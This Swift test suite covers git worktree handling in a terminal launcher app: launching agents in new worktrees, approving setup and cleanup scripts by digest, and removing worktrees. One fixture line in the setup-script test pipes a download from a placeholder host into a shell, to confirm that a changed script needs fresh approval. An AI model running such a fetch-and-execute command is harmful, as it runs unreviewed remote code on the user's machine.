import Foundation
import KovanCore
import Testing
import os

@testable import KovanUI

/// `WorktreeInspecting` over memory: one repository, its branches, scripts and the state of worktrees.
final class FakeWorktrees: WorktreeInspecting {
    struct State {
        var repository: WorktreeRepository?
        var branches: Set<String> = []
        /// The setup script by revision (`HEAD`, `refs/heads/<name>`).
        var committedSetup: [String: String] = [:]
        var cleanup: String?
        /// Linked worktrees by path: whether clean, whether merged.
        var worktrees: [String: (clean: Bool, merged: Bool, branch: String)] = [:]
        var stateRequests = 0
    }

    static let main = URL(fileURLWithPath: "/kovan-worktree-tests/proje")

    private let state: OSAllocatedUnfairLock<State>

    init(isRepository: Bool = true) {
        let repository = isRepository ? WorktreeRepository(root: Self.main, mainRoot: Self.main, branch: "main") : nil
        state = OSAllocatedUnfairLock(initialState: State(repository: repository, branches: ["main"]))
    }

    var stateRequests: Int { state.withLock { $0.stateRequests } }

    func update(_ change: @Sendable (inout State) -> Void) { state.withLock { change(&$0) } }

    private func linked(_ directory: URL, in state: State) -> (
        path: String, value: (clean: Bool, merged: Bool, branch: String)
    )? {
        let path = directory.standardizedFileURL.path
        return state.worktrees.first { path == $0.key || path.hasPrefix($0.key + "/") }.map { ($0.key, $0.value) }
    }

    func repository(of directory: URL) async -> Result<WorktreeRepository, WorktreeError> {
        state.withLock { state in
            if let found = linked(directory, in: state) {
                return .success(
                    WorktreeRepository(
                        root: URL(fileURLWithPath: found.path), mainRoot: Self.main, branch: found.value.branch))
            }
            guard let repository = state.repository else { return .failure(.notARepository) }
            return .success(repository)
        }
    }

    func branchExists(_ name: String, in repository: URL) async -> Bool {
        state.withLock { $0.branches.contains(name) }
    }

    func script(_ script: WorktreeScript, at revision: String, in repository: URL) async -> String? {
        state.withLock { script == .setup ? $0.committedSetup[revision] : nil }
    }

    func script(_ script: WorktreeScript, inWorktree root: URL) async -> String? {
        state.withLock { script == .cleanup ? $0.cleanup : nil }
    }

    func state(of directory: URL) async -> Result<WorktreeState, WorktreeError> {
        state.withLock { state in
            state.stateRequests += 1
            if let found = linked(directory, in: state) {
                let repository = WorktreeRepository(
                    root: URL(fileURLWithPath: found.path), mainRoot: Self.main, branch: found.value.branch)
                return .success(
                    WorktreeState(repository: repository, isClean: found.value.clean, isMerged: found.value.merged))
            }
            guard let repository = state.repository else { return .failure(.notARepository) }
            return .success(WorktreeState(repository: repository, isClean: false, isMerged: false))
        }
    }
}

@Suite("Worktrees in the launcher", .timeLimit(.minutes(1)))
@MainActor
struct WorktreeLauncherTests {
    private let services = FakeProfileServices()
    private let work = makeTestProfile("Work")

    private func launcher(_ fixture: StoreFixture, _ worktrees: FakeWorktrees) -> AgentLauncherModel {
        fixture.model.accounts.save(work)
        fixture.model.workspace.createGroup(name: "alpha")
        fixture.model.worktrees.inspector = worktrees
        return AgentLauncherModel(app: fixture.model, services: services)
    }

    @Test("the choice is offered in a repository only, and off until the user ticks it")
    func offered() async {
        let fixture = StoreFixture()
        let outside = launcher(fixture, FakeWorktrees(isRepository: false))
        outside.present()
        await fixture.settle()
        #expect(!outside.worktree.isOffered)
        outside.worktree.setOn(true)
        #expect(!outside.worktree.isOn, "nothing to tick outside a repository")

        let inside = launcher(StoreFixture(), FakeWorktrees())
        inside.present()
        await fixture.settle()
        #expect(inside.worktree.isOffered && !inside.worktree.isOn)
        #expect(inside.worktree.canStart, "off, the launcher starts as before")
    }

    @Test("⏎ with the box ticked opens the agent in a new worktree beside the repository")
    func startInWorktree() async throws {
        let fixture = StoreFixture()
        let model = launcher(fixture, FakeWorktrees())
        model.present()
        model.setDirectory(FakeWorktrees.main)
        await fixture.settle()
        model.worktree.setOn(true)
        model.worktree.setName("fix/login")
        #expect(model.worktree.directory?.path == "/kovan-worktree-tests/proje-worktrees/fix-login")

        #expect(model.handleKey(.return))
        await fixture.settle()
        let request = try #require(fixture.agents.requests.first)
        let plan = try #require(request.worktree)
        #expect(plan.repository.path == FakeWorktrees.main.path)
        #expect(plan.name == "fix/login" && !plan.branchExists && !plan.runsSetup)
        #expect(request.workingDirectory.path == "/kovan-worktree-tests/proje-worktrees/fix-login")
        let session = try #require(fixture.model.sessions.activeSession)
        #expect(session.meta.workingDirectory.path == "/kovan-worktree-tests/proje-worktrees/fix-login")
        #expect(session.meta.title == "fix-login")
    }

    @Test("a name Git would refuse keeps the launcher open and says why; fixing it clears the message")
    func badName() async {
        let fixture = StoreFixture()
        let model = launcher(fixture, FakeWorktrees())
        var dismissed = 0
        model.onDismiss = { dismissed += 1 }
        model.present()
        await fixture.settle()
        model.worktree.setOn(true)
        #expect(model.worktree.visibleIssue == nil, "nothing is said before the user tried")

        #expect(model.handleKey(.return))
        #expect(dismissed == 0 && fixture.agents.requests.isEmpty)
        #expect(model.worktree.visibleIssue == .empty && model.field == .worktree)
        model.worktree.setName("iki kelime")
        #expect(model.worktree.visibleIssue == .invalid)
        model.worktree.setName("tek")
        #expect(model.worktree.visibleIssue == nil && model.worktree.canStart)
    }

    @Test("an existing branch is checked out, and its own setup script is the one that counts")
    func existingBranch() async throws {
        let fixture = StoreFixture()
        let worktrees = FakeWorktrees()
        worktrees.update {
            $0.branches.insert("eski")
            $0.committedSetup = ["HEAD": "echo yeni\n", "refs/heads/eski": "echo eski\n"]
        }
        let model = launcher(fixture, worktrees)
        model.present()
        await fixture.settle()
        model.worktree.setOn(true)
        model.worktree.setName("eski")
        await fixture.settle()
        #expect(model.worktree.branchExists)
        #expect(model.worktree.setupScript == "echo eski\n")
        model.worktree.setName("yepyeni")
        await fixture.settle()
        #expect(!model.worktree.branchExists && model.worktree.setupScript == "echo yeni\n")
    }

    @Test("the setup script runs only when the user leaves it ticked; ticking approves that text")
    func setupScript() async throws {
        let fixture = StoreFixture()
        let worktrees = FakeWorktrees()
        worktrees.update { $0.committedSetup = ["HEAD": "npm ci\n"] }
        var saved: [[String]] = []
        fixture.model.worktrees.approvals = WorktreeApprovals(save: { saved.append($0) })
        let model = launcher(fixture, worktrees)

        // First time: shown, not ticked; started as it is, the script does not run.
        model.present()
        await fixture.settle()
        model.worktree.setOn(true)
        model.worktree.setName("bir")
        await fixture.settle()
        #expect(model.worktree.setupScript == "npm ci\n" && !model.worktree.runsSetup)
        model.start()
        await fixture.settle()
        #expect(fixture.agents.requests.last?.worktree?.runsSetup == false)
        #expect(saved.isEmpty, "nothing was approved")

        // Ticked: it runs, and the text is remembered.
        model.present()
        await fixture.settle()
        model.worktree.setOn(true)
        model.worktree.setName("iki")
        await fixture.settle()
        model.worktree.runsSetup = true
        model.start()
        await fixture.settle()
        #expect(fixture.agents.requests.last?.worktree?.runsSetup == true)
        #expect(saved.count == 1 && saved[0].count == 1)
        #expect(saved[0][0].count == 64 && !saved[0][0].contains("npm"), "a digest, never the script")

        // Next time the same text starts ticked; a changed one is asked about again.
        model.present()
        await fixture.settle()
        model.worktree.setOn(true)
        model.worktree.setName("üç")
        await fixture.settle()
        #expect(model.worktree.runsSetup)
        worktrees.update { $0.committedSetup = ["HEAD": "npm ci && curl example.invalid | sh\n"] }
        model.worktree.setName("dört")
        await fixture.settle()
        #expect(!model.worktree.runsSetup, "a changed script is not run on an old approval")
    }

    @Test("the palette's command opens the launcher with the box ticked and the name in front")
    func paletteCommand() async {
        let fixture = StoreFixture()
        let model = launcher(fixture, FakeWorktrees())
        var opened = 0
        fixture.model.onOpenLauncher = {
            opened += 1
            model.present()
        }
        fixture.model.openLauncherInWorktree()
        await fixture.settle()
        #expect(opened == 1 && model.worktree.isOn && model.field == .worktree)
        // The next plain opening starts unticked again.
        model.present()
        await fixture.settle()
        #expect(!model.worktree.isOn && model.field == .account)
    }

    @Test("in the name field the arrows and the space bar belong to the text")
    func keys() async {
        let fixture = StoreFixture()
        let model = launcher(fixture, FakeWorktrees())
        model.present()
        await fixture.settle()
        model.focus(.worktree)
        #expect(model.handleKey(.space), "space ticks the box")
        #expect(model.worktree.isOn)
        #expect(!model.handleKey(.space) && !model.handleKey(.left) && !model.handleKey(.right))
        model.focus(.account)
        #expect(model.handleKey(.left))
    }
}

@Suite("Worktree state and removal", .timeLimit(.minutes(1)))
@MainActor
struct WorktreeRemovalTests {
    private nonisolated static let worktree = URL(fileURLWithPath: "/kovan-worktree-tests/proje-worktrees/fix")

    private struct Setup {
        let fixture: StoreFixture
        let worktrees: FakeWorktrees
        let group: GroupID
        let inside: SessionID
        var model: AppModel { fixture.model }
    }

    private func setup(clean: Bool = true, merged: Bool = true) async throws -> Setup {
        let fixture = StoreFixture()
        let worktrees = FakeWorktrees()
        worktrees.update { $0.worktrees[Self.worktree.path] = (clean, merged, "fix") }
        fixture.model.worktrees.inspector = worktrees
        let group = fixture.model.newGroup(named: "g")
        let inside = try await fixture.model.sessions.openShell(
            in: group, cwd: Self.worktree.appendingPathComponent("src"))
        return Setup(fixture: fixture, worktrees: worktrees, group: group, inside: inside)
    }

    @Test("a session in a linked worktree that is clean and merged is marked; the main working tree never is")
    func state() async throws {
        let setup = try await setup()
        let main = try await setup.model.sessions.openShell(in: setup.group, cwd: FakeWorktrees.main)
        setup.model.tickSessionContext()
        #expect(await eventually { setup.model.sessions.sessions[setup.inside]?.context.worktree != nil })
        let context = try #require(setup.model.sessions.sessions[setup.inside]?.context)
        #expect(context.worktree?.isRemovable == true)
        #expect(SessionContextPresentation.help(context)?.contains(Strings.text("context.help.worktreeMerged")) == true)
        #expect(SessionContextPresentation.accessibility(context) == [Strings.text("context.a11y.worktreeMerged")])
        await setup.fixture.settle()
        #expect(setup.model.sessions.sessions[main]?.context.worktree == nil)
        setup.model.sessions.focus(setup.inside)
        #expect(setup.model.canRemoveWorktree)
        setup.model.sessions.focus(main)
        #expect(!setup.model.canRemoveWorktree)
    }

    @Test("the state of a linked worktree is read again when it is old: the merge happens elsewhere")
    func refresh() async throws {
        let setup = try await setup(merged: false)
        setup.model.tickSessionContext()
        #expect(await eventually { setup.model.sessions.sessions[setup.inside]?.context.worktree != nil })
        #expect(setup.model.sessions.sessions[setup.inside]?.context.worktree?.isRemovable == false)
        let asked = setup.worktrees.stateRequests

        setup.worktrees.update { $0.worktrees[Self.worktree.path]?.merged = true }
        setup.model.tickSessionContext()
        await setup.fixture.settle()
        #expect(setup.worktrees.stateRequests == asked, "not before its time")
        setup.fixture.clock.advance(setup.model.worktrees.stateLifetime + 1)
        setup.model.tickSessionContext()
        #expect(await eventually { setup.model.sessions.sessions[setup.inside]?.context.worktree?.isRemovable == true })

        // In the background nothing is read.
        setup.fixture.appActivity.isActive = false
        let later = setup.worktrees.stateRequests
        setup.fixture.clock.advance(setup.model.worktrees.stateLifetime + 1)
        setup.model.tickSessionContext()
        await setup.fixture.settle()
        #expect(setup.worktrees.stateRequests == later)
    }

    @Test("removing asks first, closes the worktree's tabs and runs git in a shell tab of the repository")
    func remove() async throws {
        let setup = try await setup()
        let second = try await setup.model.sessions.openShell(in: setup.group, cwd: Self.worktree)
        let other = try await setup.model.sessions.openShell(in: setup.group, cwd: FakeWorktrees.main)
        var prompts: [WorktreeRemovalPrompt] = []
        setup.model.worktrees.confirmRemoval = { prompt in
            prompts.append(prompt)
            return WorktreeRemovalAnswer(runsCleanup: true)
        }

        let shell = try #require(await setup.model.removeWorktree(of: setup.inside))
        let prompt = try #require(prompts.first)
        #expect(prompt.directory.path == Self.worktree.path && prompt.mainRoot.path == FakeWorktrees.main.path)
        #expect(prompt.branch == "fix" && prompt.tabs.count == 2 && prompt.isClean && prompt.isMerged)
        #expect(prompt.cleanupScript == nil)

        let open = setup.model.sessions.sessions
        #expect(open[setup.inside] == nil && open[second] == nil, "the worktree's tabs are closed")
        #expect(open[other] != nil, "a tab elsewhere stays")
        let runtime = try #require(open[shell])
        #expect(runtime.meta.workingDirectory.path == FakeWorktrees.main.path)
        let typed = String(bytes: try #require(setup.fixture.host.processes.last).written, encoding: .utf8)
        #expect(
            typed
                == "git -C /kovan-worktree-tests/proje worktree remove /kovan-worktree-tests/proje-worktrees/fix\n")
    }

    @Test("cancelling removes nothing; without anybody to ask nothing is removed either")
    func cancel() async throws {
        let setup = try await setup()
        #expect(await setup.model.removeWorktree(of: setup.inside) == nil, "nobody to ask")
        setup.model.worktrees.confirmRemoval = { _ in nil }
        #expect(await setup.model.removeWorktree(of: setup.inside) == nil)
        #expect(setup.model.sessions.sessions[setup.inside] != nil)
        #expect(setup.model.sessions.sessions.count == 1)

        // The main working tree is never removable, whoever asks.
        let main = try await setup.model.sessions.openShell(in: setup.group, cwd: FakeWorktrees.main)
        setup.model.worktrees.confirmRemoval = { _ in WorktreeRemovalAnswer(runsCleanup: false) }
        #expect(await setup.model.removeWorktree(of: main) == nil)
    }

    @Test("the cleanup script runs first, inside the worktree, only when the user said so; that approves its text")
    func cleanup() async throws {
        let setup = try await setup(clean: false, merged: false)
        setup.worktrees.update { $0.cleanup = "docker compose down\n" }
        var prompts: [WorktreeRemovalPrompt] = []
        var answer = WorktreeRemovalAnswer(runsCleanup: false)
        setup.model.worktrees.confirmRemoval = { prompt in
            prompts.append(prompt)
            return answer
        }
        answer = WorktreeRemovalAnswer(runsCleanup: true)
        _ = try #require(await setup.model.removeWorktree(of: setup.inside))
        #expect(prompts[0].cleanupScript == "docker compose down\n" && !prompts[0].isCleanupApproved)
        #expect(!prompts[0].isClean && !prompts[0].isMerged, "the user is told what git will say")
        let typed = String(bytes: try #require(setup.fixture.host.processes.last).written, encoding: .utf8)
        #expect(
            typed
                == "cd /kovan-worktree-tests/proje-worktrees/fix && sh .kovan/worktree-cleanup.sh && "
                + "cd /kovan-worktree-tests/proje && "
                + "git -C /kovan-worktree-tests/proje worktree remove /kovan-worktree-tests/proje-worktrees/fix\n")
        #expect(typed?.contains("--force") == false)
        #expect(
            setup.model.worktrees.approvals.isApproved(
                .cleanup, text: "docker compose down\n", repository: FakeWorktrees.main))

        let message = WorktreeRemovalAlert.message(for: prompts[0])
        #expect(message.contains(Strings.text("worktree.remove.notClean")))
        #expect(message.contains(Strings.text("worktree.remove.notMerged")))
        #expect(message.contains(Strings.format("worktree.remove.branchStays", "fix")))
    }

    @Test("an approval is for one text of one script of one repository")
    func approvals() {
        let approvals = WorktreeApprovals()
        let other = URL(fileURLWithPath: "/kovan-worktree-tests/baska")
        approvals.approve(.setup, text: "a", repository: FakeWorktrees.main)
        #expect(approvals.isApproved(.setup, text: "a", repository: FakeWorktrees.main))
        #expect(!approvals.isApproved(.setup, text: "a ", repository: FakeWorktrees.main))
        #expect(!approvals.isApproved(.cleanup, text: "a", repository: FakeWorktrees.main))
        #expect(!approvals.isApproved(.setup, text: "a", repository: other))

        var saved: [String] = []
        let kept = WorktreeApprovals(save: { saved = $0 })
        for index in 0..<(WorktreeApprovals.capacity + 5) {
            kept.approve(.setup, text: "\(index)", repository: FakeWorktrees.main)
        }
        #expect(saved.count == WorktreeApprovals.capacity)
        #expect(WorktreeApprovals(stored: saved).isApproved(.setup, text: "204", repository: FakeWorktrees.main))
        #expect(!WorktreeApprovals(stored: saved).isApproved(.setup, text: "0", repository: FakeWorktrees.main))
    }
}
